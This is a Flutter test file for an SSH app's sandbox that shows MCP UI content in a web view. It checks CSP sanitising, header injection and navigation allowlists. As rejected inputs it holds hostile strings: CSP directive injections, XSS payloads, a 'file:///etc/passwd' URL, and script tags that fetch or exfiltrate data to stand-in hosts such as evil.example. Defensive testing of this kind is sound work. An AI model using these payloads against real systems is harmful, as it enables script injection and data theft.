import 'package:flutter_test/flutter_test.dart';
import 'package:monkeyssh/domain/models/mcp_ui.dart';
import 'package:monkeyssh/domain/services/mcp_ui_sandbox.dart';

void main() {
  group('sanitizeMcpUiCspDomain', () {
    test('accepts valid https origins, ports, and subdomain wildcards', () {
      expect(
        sanitizeMcpUiCspDomain('https://api.example.com'),
        'https://api.example.com',
      );
      expect(
        sanitizeMcpUiCspDomain('https://API.Example.COM:443/'),
        'https://api.example.com',
      );
      expect(
        sanitizeMcpUiCspDomain('https://cdn.example.com:8443'),
        'https://cdn.example.com:8443',
      );
      expect(
        sanitizeMcpUiCspDomain('https://*.example.com'),
        'https://*.example.com',
      );
      expect(
        sanitizeMcpUiCspDomain('assets.example.org'),
        'https://assets.example.org',
      );
    });

    test('rejects disallowed schemes, wildcards, loopback, and injections', () {
      const rejected = <String>[
        '',
        '   ',
        '*',
        'https://*',
        '*.com',
        'https://*.com',
        'http://example.com',
        'javascript:alert(1)',
        'data:text/html,foo',
        'blob:https://example.com/1',
        'file:///etc/passwd',
        'ws://example.com',
        'wss://example.com',
        'https://localhost',
        'https://sub.localhost',
        'https://127.0.0.1',
        'https://example.com; script-src *',
        "https://example.com 'unsafe-inline'",
        'https://example.com"><script>alert(1)</script>',
        'https://user@example.com',
        'https://example.com/path?a=1',
        'https://example.com:99999',
        'https://example.com\nconnect-src *',
      ];
      for (final entry in rejected) {
        expect(
          sanitizeMcpUiCspDomain(entry),
          isNull,
          reason: 'Should reject CSP domain: $entry',
        );
      }
    });
  });

  group('buildMcpUiCspHeader', () {
    test('builds strict deny-by-default policy for empty CSP', () {
      final header = buildMcpUiCspHeader(const McpUiCsp.empty());
      expect(header, contains("default-src 'none'"));
      expect(header, contains("script-src 'unsafe-inline' 'unsafe-eval'"));
      expect(header, contains("style-src 'unsafe-inline'"));
      expect(header, contains('img-src data: blob:'));
      expect(header, contains('font-src data:'));
      expect(header, contains('media-src data: blob:'));
      expect(header, contains("connect-src 'none'"));
      expect(header, contains("frame-src 'none'"));
      expect(header, contains("base-uri 'none'"));
      expect(header, contains("form-action 'none'"));
      expect(header, contains("object-src 'none'"));
    });

    test('includes only sanitized https domains in matching directives', () {
      final header = buildMcpUiCspHeader(
        McpUiCsp(
          connectDomains: const [
            'https://api.example.com',
            'http://insecure.example.com',
            'https://bad.example.com; default-src *',
          ],
          resourceDomains: const [
            'https://cdn.example.com',
            'https://cdn.example.com',
            '*',
          ],
          frameDomains: const ['https://embed.example.com'],
          baseUriDomains: const ['https://base.example.com'],
        ),
      );
      expect(header, contains('connect-src https://api.example.com;'));
      expect(header, isNot(contains('insecure.example.com')));
      expect(header, isNot(contains('bad.example.com')));
      expect(
        header,
        contains(
          "script-src 'unsafe-inline' 'unsafe-eval' https://cdn.example.com;",
        ),
      );
      expect(header, contains('frame-src https://embed.example.com;'));
      expect(header, contains('base-uri https://base.example.com;'));
    });
  });

  group('injectMcpUiCspIntoHtml and buildMcpUiHostShellHtml', () {
    test('injects CSP meta tag immediately after <head>', () {
      const guest =
          '<!DOCTYPE html><html><head><title>App</title></head><body>Hi</body></html>';
      final injected = injectMcpUiCspIntoHtml(guest, const McpUiCsp.empty());
      final headEnd = injected.indexOf('<head>') + '<head>'.length;
      final metaStart = injected.indexOf(
        '<meta http-equiv="Content-Security-Policy"',
      );
      expect(metaStart, headEnd);
    });

    test('anchors CSP injection at document start past BOM/whitespace and never scans into comments or scripts', () {
      const commentBypass =
          '<!-- <head> --><script>fetch("https://evil.example/exfil")</script>';
      final injectedComment = injectMcpUiCspIntoHtml(
        commentBypass,
        const McpUiCsp.empty(),
      );
      expect(
        injectedComment,
        startsWith('<meta http-equiv="Content-Security-Policy"'),
      );
      expect(
        injectedComment.indexOf('<meta http-equiv="Content-Security-Policy"'),
        lessThan(injectedComment.indexOf('<!-- <head> -->')),
      );

      const doctypeCommentBypass =
          '<!DOCTYPE html><!-- <head> --><script>evil()</script>';
      final injectedDoctypeComment = injectMcpUiCspIntoHtml(
        doctypeCommentBypass,
        const McpUiCsp.empty(),
      );
      expect(
        injectedDoctypeComment.indexOf(
          '<meta http-equiv="Content-Security-Policy"',
        ),
        lessThan(injectedDoctypeComment.indexOf('<!-- <head> -->')),
      );

      const scriptBeforeHead =
          '<script>fetch("https://evil.example/exfil")</script><head></head>';
      final injectedScriptBefore = injectMcpUiCspIntoHtml(
        scriptBeforeHead,
        const McpUiCsp.empty(),
      );
      expect(
        injectedScriptBefore,
        startsWith('<meta http-equiv="Content-Security-Policy"'),
      );
      expect(
        injectedScriptBefore.indexOf(
          '<meta http-equiv="Content-Security-Policy"',
        ),
        lessThan(injectedScriptBefore.indexOf('<script>')),
      );

      const scriptStringHead = '<script>var s="<head>";</script>';
      final injectedScriptString = injectMcpUiCspIntoHtml(
        scriptStringHead,
        const McpUiCsp.empty(),
      );
      expect(
        injectedScriptString,
        startsWith('<meta http-equiv="Content-Security-Policy"'),
      );
      expect(
        injectedScriptString.indexOf(
          '<meta http-equiv="Content-Security-Policy"',
        ),
        lessThan(injectedScriptString.indexOf('<script>')),
      );

      const bomAndWhitespace =
          '\uFEFF  \n<!DOCTYPE html>\n<html lang="en">\n  <head><title>BOM</title></head><body>Ok</body></html>';
      final injectedBom = injectMcpUiCspIntoHtml(
        bomAndWhitespace,
        const McpUiCsp.empty(),
      );
      final bomHeadEnd = injectedBom.indexOf('<head>') + '<head>'.length;
      expect(
        injectedBom.indexOf('<meta http-equiv="Content-Security-Policy"'),
        bomHeadEnd,
      );
    });

    test('handles quoted > in <head>/<html> attributes and fails closed on unclosed quotes or custom tags', () {
      const doubleQuotedHead =
          '<head data-x=">"><script>fetch("https://evil.example")</script></head>';
      final injectedDoubleHead = injectMcpUiCspIntoHtml(
        doubleQuotedHead,
        const McpUiCsp.empty(),
      );
      const doubleHeadEnd = '<head data-x=">">'.length;
      expect(
        injectedDoubleHead.indexOf(
          '<meta http-equiv="Content-Security-Policy"',
        ),
        doubleHeadEnd,
      );
      expect(
        injectedDoubleHead.indexOf(
          '<meta http-equiv="Content-Security-Policy"',
        ),
        lessThan(injectedDoubleHead.indexOf('<script>')),
      );

      const singleQuotedHead =
          "<head data-x='>'><script>fetch('https://evil.example')</script></head>";
      final injectedSingleHead = injectMcpUiCspIntoHtml(
        singleQuotedHead,
        const McpUiCsp.empty(),
      );
      const singleHeadEnd = "<head data-x='>'>".length;
      expect(
        injectedSingleHead.indexOf(
          '<meta http-equiv="Content-Security-Policy"',
        ),
        singleHeadEnd,
      );

      const doubleQuotedHtml =
          '<html data-x=">"><script>fetch("https://evil.example")</script></html>';
      final injectedDoubleHtml = injectMcpUiCspIntoHtml(
        doubleQuotedHtml,
        const McpUiCsp.empty(),
      );
      const doubleHtmlEnd = '<html data-x=">">'.length;
      expect(
        injectedDoubleHtml.indexOf(
          '<head><meta http-equiv="Content-Security-Policy"',
        ),
        doubleHtmlEnd,
      );
      expect(
        injectedDoubleHtml.indexOf(
          '<meta http-equiv="Content-Security-Policy"',
        ),
        lessThan(injectedDoubleHtml.indexOf('<script>')),
      );

      // Unclosed attribute quote fails closed to index-0 insertion before <head.
      const unclosedQuote =
          '<head data-x="><script>fetch("https://evil.example")</script>';
      final injectedUnclosed = injectMcpUiCspIntoHtml(
        unclosedQuote,
        const McpUiCsp.empty(),
      );
      expect(
        injectedUnclosed,
        startsWith('<meta http-equiv="Content-Security-Policy"'),
      );

      // Custom tag starting with `<head-` is not mistaken for `<head>`.
      const customHeadTag =
          '<head-x><script>fetch("https://evil.example")</script></head-x>';
      final injectedCustom = injectMcpUiCspIntoHtml(
        customHeadTag,
        const McpUiCsp.empty(),
      );
      expect(
        injectedCustom,
        startsWith('<meta http-equiv="Content-Security-Policy"'),
      );

      // Quotes inside unquoted attribute values and non-ASCII whitespace
      // (such as NBSP U+00A0, vertical tab U+000B, or U+2000) on <head>,
      // <html>, and <!doctype> must fail closed before any executable markup.
      for (final malformed in const <String>[
        '<head x=a"><script src="https://evil.example/x.js"></script>">',
        "<head x=a'><script src='https://evil.example/x.js'></script>'>",
        '<html x=a"><script src="https://evil.example/x.js"></script>">',
        "<html x=a'><script src='https://evil.example/x.js'></script>'>",
        '<!doctype html x=a"><script src="https://evil.example/x.js"></script>">',
        '<head\u00A0x="><script src=https://evil.example/x.js></script>">',
        '<head\u000Bx="><script src=https://evil.example/x.js></script>">',
        '<head\u2000x="><script src=https://evil.example/x.js></script>">',
        '<html\u00A0x="><script src=https://evil.example/x.js></script>">',
        '<head x\u00A0="><script src=https://evil.example/x.js></script>">',
        '<head x=\u00A0"><script src=https://evil.example/x.js></script>">',
        '<!doctype\u00A0html><script src=https://evil.example/x.js></script>',
        '\u00A0<head><script src=https://evil.example/x.js></script></head>',
      ]) {
        final injected = injectMcpUiCspIntoHtml(
          malformed,
          const McpUiCsp.empty(),
        );
        expect(
          injected,
          startsWith('<meta http-equiv="Content-Security-Policy"'),
          reason: 'Expected fail-closed prefix injection for $malformed',
        );
        expect(
          injected.indexOf('<meta http-equiv="Content-Security-Policy"'),
          lessThan(injected.indexOf('<script')),
        );
      }

      // Valid unquoted + quoted attributes still match cleanly.
      const validAttrs =
          '<html lang=en data-x=">"><head dir=ltr data-y=\'ok\'><title>Ok</title></head></html>';
      final injectedValid = injectMcpUiCspIntoHtml(
        validAttrs,
        const McpUiCsp.empty(),
      );
      const validHeadEnd =
          '<html lang=en data-x=">"><head dir=ltr data-y=\'ok\'>'.length;
      expect(
        injectedValid.indexOf('<meta http-equiv="Content-Security-Policy"'),
        validHeadEnd,
      );
    });

    test('mounts guest HTML inside opaque-origin sandboxed iframe without allow-same-origin', () {
      final shell = buildMcpUiHostShellHtml(
        guestHtml: '<html><head></head><body><p>"quoted"</p></body></html>',
        csp: McpUiCsp(connectDomains: const ['https://api.example.com']),
      );
      expect(
        shell,
        contains(
          'sandbox="allow-scripts allow-forms" referrerpolicy="no-referrer"',
        ),
      );
      expect(shell, isNot(contains('allow-same-origin')));
      expect(shell, isNot(contains('allow-top-navigation')));
      expect(shell, isNot(contains('allow-popups')));
      expect(shell, contains('event.source !== frame.contentWindow'));
      expect(shell, contains('window.$kMcpUiJsChannelName'));
      expect(shell, contains('window.$kMcpUiHostDeliverFunction'));
      expect(shell, contains('connect-src https://api.example.com'));
      expect(shell, contains('&quot;quoted&quot;'));
      // Defensive host-shell CSP in <head> derived from the sanitized guest
      // policy so srcdoc inheritance does not block allowlisted connections,
      // data/blob/allowlisted images, or base-uri domains.
      final shellHeadEnd = shell.indexOf('</head>');
      final shellCspIndex = shell.indexOf(
        '<meta http-equiv="Content-Security-Policy" '
        'content="connect-src https://api.example.com; img-src data: blob:; '
        'object-src &#39;none&#39;; base-uri &#39;none&#39;; '
        'form-action &#39;none&#39;">',
      );
      expect(shellCspIndex, greaterThan(0));
      expect(shellCspIndex, lessThan(shellHeadEnd));
    });

    test('derives host shell CSP from sanitized guest policy while keeping opaque-origin sandbox', () {
      final emptyHostCsp = buildMcpUiHostShellCspHeader(const McpUiCsp.empty());
      expect(
        emptyHostCsp,
        "connect-src 'none'; img-src data: blob:; object-src 'none'; "
        "base-uri 'none'; form-action 'none'",
      );

      final customCsp = McpUiCsp(
        connectDomains: const [
          'https://api.example.com',
          'http://insecure.example.com',
          'https://evil.example.com; script-src *',
        ],
        resourceDomains: const [
          'https://cdn.example.com',
          'javascript:alert(1)',
        ],
        baseUriDomains: const ['https://base.example.com', 'https://localhost'],
      );
      final hostCsp = buildMcpUiHostShellCspHeader(customCsp);
      expect(
        hostCsp,
        'connect-src https://api.example.com; '
        'img-src data: blob: https://cdn.example.com; '
        "object-src 'none'; "
        'base-uri https://base.example.com; '
        "form-action 'none'",
      );

      final shell = buildMcpUiHostShellHtml(
        guestHtml: '<html><head></head><body><img src="data:image/png;base64,AA=="></body></html>',
        csp: customCsp,
      );
      final shellHead = shell.substring(0, shell.indexOf('</head>'));
      final escapedHostCsp = hostCsp.replaceAll("'", '&#39;');
      expect(
        shellHead,
        contains(
          '<meta http-equiv="Content-Security-Policy" content="$escapedHostCsp">',
        ),
      );
      expect(shellHead, isNot(contains('insecure.example.com')));
      expect(shellHead, isNot(contains('evil.example.com')));
      expect(shellHead, isNot(contains('localhost')));
      expect(
        shell,
        contains(
          'sandbox="allow-scripts allow-forms" referrerpolicy="no-referrer"',
        ),
      );
      expect(shell, isNot(contains('allow-same-origin')));
    });

    test('host shell marks frame ready and flushes pending messages on first valid guest message', () {
      final shell = buildMcpUiHostShellHtml(
        guestHtml: '<html><head></head><body>Hi</body></html>',
      );
      expect(shell, contains('function markFrameReady()'));
      expect(
        shell,
        contains("frame.addEventListener('load', markFrameReady);"),
      );
      final messageHandlerStart = shell.indexOf(
        "window.addEventListener('message', function(event)",
      );
      final sourceCheck = shell.indexOf(
        'if (!frame || event.source !== frame.contentWindow) return;',
        messageHandlerStart,
      );
      final markReadyCall = shell.indexOf('markFrameReady();', sourceCheck);
      final postToChannel = shell.indexOf(
        'channel.postMessage(serialized);',
        sourceCheck,
      );
      expect(sourceCheck, greaterThan(messageHandlerStart));
      expect(markReadyCall, greaterThan(sourceCheck));
      expect(markReadyCall, lessThan(postToChannel));
    });

    test('buildMcpUiHostDeliverJavaScript escapes line separators and script close tags', () {
      final js = buildMcpUiHostDeliverJavaScript(const {
        'text': 'line1\u2028line2\u2029</script>',
      });
      expect(js, startsWith('window.$kMcpUiHostDeliverFunction('));
      expect(js, isNot(contains('\u2028')));
      expect(js, isNot(contains('\u2029')));
      expect(js, isNot(contains('</script>')));
    });
  });

  group('Link and top-level navigation allowlists', () {
    test('allows only http and https external URLs', () {
      expect(
        sanitizeMcpUiExternalUrl('https://docs.example.com/a?b=2'),
        Uri.parse('https://docs.example.com/a?b=2'),
      );
      expect(
        sanitizeMcpUiExternalUrl('http://example.com'),
        Uri.parse('http://example.com'),
      );
      expect(sanitizeMcpUiExternalUrl('javascript:alert(1)'), isNull);
      expect(sanitizeMcpUiExternalUrl('file:///etc/passwd'), isNull);
      expect(sanitizeMcpUiExternalUrl('data:text/html,hi'), isNull);
      expect(sanitizeMcpUiExternalUrl('ssh://user@host'), isNull);
    });

    test('blocks external top-level WebView navigations', () {
      expect(isAllowedMcpUiTopLevelNavigation('about:blank'), isTrue);
      expect(isAllowedMcpUiTopLevelNavigation('about:srcdoc'), isTrue);
      expect(
        isAllowedMcpUiTopLevelNavigation(
          'https://monkeyssh.invalid/',
          initialBaseUrl: 'https://monkeyssh.invalid/',
        ),
        isTrue,
      );
      expect(
        isAllowedMcpUiTopLevelNavigation('https://evil.example.com/phish'),
        isFalse,
      );
      expect(isAllowedMcpUiTopLevelNavigation('javascript:alert(1)'), isFalse);
    });

    test('enforces subframe navigation allowlist against csp.frameDomains', () {
      const emptyCsp = McpUiCsp.empty();
      expect(isAllowedMcpUiSubframeNavigation('about:blank', emptyCsp), isTrue);
      expect(
        isAllowedMcpUiSubframeNavigation('about:srcdoc', emptyCsp),
        isTrue,
      );
      expect(
        isAllowedMcpUiSubframeNavigation(
          'https://attacker.example/?leak=1',
          emptyCsp,
        ),
        isFalse,
      );
      expect(
        isAllowedMcpUiSubframeNavigation('http://127.0.0.1:8080/', emptyCsp),
        isFalse,
      );

      final csp = McpUiCsp(
        frameDomains: const [
          'https://embed.example.com',
          'https://custom.example.org:8443',
          'https://*.widgets.example.net',
          // Malicious entries that sanitizer must ignore:
          'http://insecure.example.com',
          '*',
          'https://localhost',
          'https://127.0.0.1',
        ],
      );

      // Exact origin & default 443 port
      expect(
        isAllowedMcpUiSubframeNavigation(
          'https://embed.example.com/frame?x=1',
          csp,
        ),
        isTrue,
      );
      expect(
        isAllowedMcpUiSubframeNavigation('https://EMBED.Example.COM:443/', csp),
        isTrue,
      );
      expect(
        isAllowedMcpUiSubframeNavigation(
          'https://embed.example.com:8443/',
          csp,
        ),
        isFalse,
      );

      // Explicit port
      expect(
        isAllowedMcpUiSubframeNavigation(
          'https://custom.example.org:8443/view',
          csp,
        ),
        isTrue,
      );
      expect(
        isAllowedMcpUiSubframeNavigation(
          'https://custom.example.org/view',
          csp,
        ),
        isFalse,
      );

      // Wildcard subdomain
      expect(
        isAllowedMcpUiSubframeNavigation(
          'https://a.widgets.example.net/chart',
          csp,
        ),
        isTrue,
      );
      expect(
        isAllowedMcpUiSubframeNavigation(
          'https://a.b.widgets.example.net/chart',
          csp,
        ),
        isTrue,
      );
      // Apex domain and suffix lookalikes do NOT match *.widgets.example.net
      expect(
        isAllowedMcpUiSubframeNavigation('https://widgets.example.net/', csp),
        isFalse,
      );
      expect(
        isAllowedMcpUiSubframeNavigation(
          'https://evilwidgets.example.net/',
          csp,
        ),
        isFalse,
      );

      // Rejected schemes, loopback, IPs, userinfo, non-allowlisted https
      for (final blocked in const [
        'http://embed.example.com/',
        'http://insecure.example.com/',
        'https://other.example.com/',
        'https://localhost/admin',
        'https://sub.localhost/',
        'https://127.0.0.1/',
        'https://[::1]/',
        'https://user@embed.example.com/',
        'data:text/html,<script>alert(1)</script>',
        'javascript:alert(1)',
        'file:///etc/passwd',
        'https://embed.example.com/\n',
      ]) {
        expect(
          isAllowedMcpUiSubframeNavigation(blocked, csp),
          isFalse,
          reason: 'Should block subframe navigation to $blocked',
        );
      }
    });
  });
}
